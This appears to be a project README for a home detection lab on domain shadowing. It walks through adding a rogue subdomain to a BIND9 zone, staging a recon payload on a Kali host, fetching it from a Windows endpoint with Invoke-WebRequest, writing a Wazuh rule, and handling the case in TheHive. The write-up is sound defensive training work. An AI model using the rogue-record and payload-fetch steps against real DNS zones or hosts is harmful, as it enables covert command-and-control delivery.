# Domain Shadowing Attack Simulation, Detection & Incident Response Lab

![MITRE ATT&CK](https://img.shields.io/badge/MITRE%20ATT%26CK-T1584.001-red)
![SIEM](https://img.shields.io/badge/SIEM-Wazuh-blue)
![Telemetry](https://img.shields.io/badge/Telemetry-Sysmon%20Event%2022-orange)
![Case Management](https://img.shields.io/badge/Case%20Management-TheHive%20%26%20Cortex-yellow)

## Overview
This project demonstrates an end-to-end Blue Team detection engineering and incident response workflow against a Domain Shadowing attack (**MITRE ATT&CK T1584.001**). In a real-world Domain Shadowing scenario, adversaries compromise legitimate domain registrar credentials to silently create unauthorized subdomains pointing to malicious Command-and-Control (C2) infrastructure, bypassing traditional domain-reputation filters.

In this lab, I simulated internal DNS infrastructure abuse, tuned Windows Sysmon telemetry to capture .local DNS queries (Event ID 22), engineered a custom Wazuh SIEM detection rule (100510), and executed full alert triage, IOC enrichment, and case closure using TheHive and Cortex.

---

## Lab Architecture & Environment

| Role | Operating System | Hostname / IP | Tools & Services |
| :--- | :--- | :--- | :--- |
| SOC Server & DNS | Ubuntu Linux | ns1.lab.local (192.168.239.130) | Wazuh Manager, BIND9 DNS, TheHive, Cortex |
| Victim Endpoint | Windows 10 | DESKTOP-I9QMDH9 (192.168.239.120) | Wazuh Agent, Sysmon (sysmonconfig.xml), PowerShell |
| Attacker / C2 | Kali Linux | kali.lab.local (192.168.239.129) | Python HTTP Server (Hosting staged payload) |

---

## Phase 1: Attack Simulation

### 1. Rogue Subdomain Creation (BIND9 DNS Shadowing)
To simulate an attacker creating a stealthy subdomain under a trusted domain zone, an A record (v9a7j4c59.lab.local) was added to the authoritative BIND9 zone file (/etc/bind/db.lab.local), resolving directly to the Kali Linux C2 IP (192.168.239.129).

; /etc/bind/db.lab.local
@         IN  NS  ns1.lab.local.
ns1       IN  A   192.168.239.130
win10     IN  A   192.168.239.120
kali      IN  A   192.168.239.129
v9a7j4c59 IN  A   192.168.239.129
![BIND9 Zone Configuration](Dns-Shadowing/Screenshot%20from%202026-12-04%2018-42-57.png)

### 2. C2 Staging & Victim DNS Resolution / Payload Fetch
On the Kali Linux host (192.168.239.129), a staging directory was created hosting index.html and payload.txt (whoami && ipconfig /all), served via a Python HTTP listener on port 80:

mkdir -p ~/domain-shadowing && cd ~/domain-shadowing
echo "<h1>Trusted Portal - Malicious C2 Server</h1>" > index.html
echo "whoami && ipconfig /all" > payload.txt
sudo python3 -m http.server 80
![Kali C2 Server](Dns-Shadowing/02-kali-c2-server.png)

On the Windows 10 victim endpoint (DESKTOP-I9QMDH9), PowerShell was used to flush the local DNS resolver cache, verify DNS resolution of v9a7j4c59.lab.local to 192.168.239.129 via nslookup, and fetch payload.txt (HTTP 200 OK) via Invoke-WebRequest:

ipconfig /flushdns
nslookup v9a7j4c59.lab.local
Invoke-WebRequest -Uri "[http://v9a7j4c59.lab.local/payload.txt](http://v9a7j4c59.lab.local/payload.txt)" -UseBasicParsing
| DNS Resolution & Request Initiation | HTTP 200 OK Payload Response |
| :---: | :---: |
| ![Windows 10 DNS Lookup](Dns-Shadowing/03-win10-dns-lookup.png) | ![Windows 10 HTTP Response](Dns-Shadowing/04-win10-web-response.png) |

---

## Phase 2: Telemetry Tuning & Detection Engineering
### 2. Custom Wazuh Detection Rule
A custom high-severity detection rule (ID: 100510, Level: 12) was authored in /var/ossec/etc/rules/local_rules.xml to inspect Sysmon Event ID 22 logs (if_sid: 61650) and alert whenever an endpoint queries the shadowed subdomain:

<group name="sysmon,dns_shadowing,">
  <rule id="100510" level="12">
    <if_sid>61650</if_sid>
    <field name="win.eventdata.queryName" type="pcre2">v9a7j4c59\.lab\.local</field>
    <description>Possible Domain Shadowing: Suspicious DNS query for $(win.eventdata.queryName) by $(win.eventdata.image)</description>
    <mitre>
      <id>T1584.001</id>
    </mitre>
  </rule>
</group>
### 3. SIEM Alert Verification
Immediately upon querying v9a7j4c59.lab.local from DESKTOP-I9QMDH9, Wazuh triggered a Level 12 alert capturing the initiating binary (powershell.exe), queried domain (v9a7j4c59.lab.local), resolved C2 IP (192.168.239.129), and MITRE ATT&CK mapping (T1584.001).

![Wazuh Alert Dashboard](Dns-Shadowing/Screenshot%20from%202026-12-04%2022-03-26.png)

![Wazuh Document Details](Dns-Shadowing/Screenshot%20from%202026-12-04%2022-04-14.png)

---

## Phase 3: Incident Response & Enrichment (TheHive & Cortex)

### 1. Alert Triage & Case Creation
The Wazuh alert was forwarded to TheHive and escalated into Case #87 (Domain Shadowing Attack - v9a7j4c59.lab.local) with Severity: High and TLP:AMBER.

| Incoming Alert Queue in TheHive | Case #87 Investigation Overview |
| :---: | :---: |
| ![TheHive Alerts](Dns-Shadowing/Screenshot%20from%202026-12-04%2022-09-22.png) | ![TheHive Case Overview](Dns-Shadowing/Screenshot%20from%202026-12-04%2022-18-17.png) |

### 2. MITRE ATT&CK TTP Mapping
The incident was mapped in TheHive's TTPs tab to **Resource Development -> Compromise Infrastructure: Domains (T1584.001)** to document the adversary's DNS staging technique.

| TTP Mapping (T1584.001) | MITRE ATT&CK Technique Preview |
| :---: | :---: |
| ![TheHive TTPs](Dns-Shadowing/Screenshot%20from%202026-12-04%2022-38-39.png) | ![TheHive TTP Preview](Dns-Shadowing/Screenshot%20from%202026-12-04%2022-38-50.png) |

### 3. Observable Extraction & Cortex Enrichment
Two Indicators of Compromise (Observables) were added, flagged as **IOC and Sighted, and enriched via Cortex** (VirusTotal_GetReport_3_1):
- Domain: v9a7j4c59.lab.local (Tags: domain-shadowing, malicious-subdomain, dns)
- IP Address: 192.168.239.129 (Tags: c2-server, attacker-ip)

![TheHive Observables List](Dns-Shadowing/Screenshot%20from%202026-12-04%2022-39-12.png)

| IP Observable Enrichment (192.168.239.129) | Domain Observable Enrichment (v9a7j4c59.lab.local) |
| :---: | :---: |
| ![IP Observable](Dns-Shadowing/Screenshot%20from%202026-12-04%2022-39-20.png) | ![Domain Observable](Dns-Shadowing/Screenshot%20from%202026-12-04%2022-39-28.png) |

### 4. Case Closure & Verdict
- Classification: True Positive
- Impact Assessment: No Impact — Detection occurred at the DNS resolution and payload-fetch stage prior to script execution, enabling containment before host compromise.

---

## Remediation & Defensive Recommendations
1. DNS & Registrar Security: Enforce Multi-Factor Authentication (MFA) and registrar lock on domain registrar accounts, and audit DNS zone modification logs regularly for unauthorized subdomains.
2. Network Containment & DNS Sinkholing: Block outbound connections to 192.168.239.129 at the perimeter firewall and sinkhole v9a7j4c59.lab.local on internal DNS servers.
3. PowerShell Hardening: Enable PowerShell Script Block Logging (Event ID 4104) and Constrained Language Mode to restrict unauthorized web requests and in-memory script execution.
### 1. Sysmon DNS Telemetry Tuning (Event ID 22)
Standard Sysmon configurations (such as SwiftOnSecurity) exclude .local domains by default to minimize noise in Active Directory networks. To gain visibility into internal DNS shadowing, the active Sysmon configuration (C:\Lab\WinEndPointProject\sysmonconfig.xml) was modified to remove .local exclusions and reloaded via Sysmon64.exe -c, enabling Sysmon Event ID 22 (DnsQuery) logging.
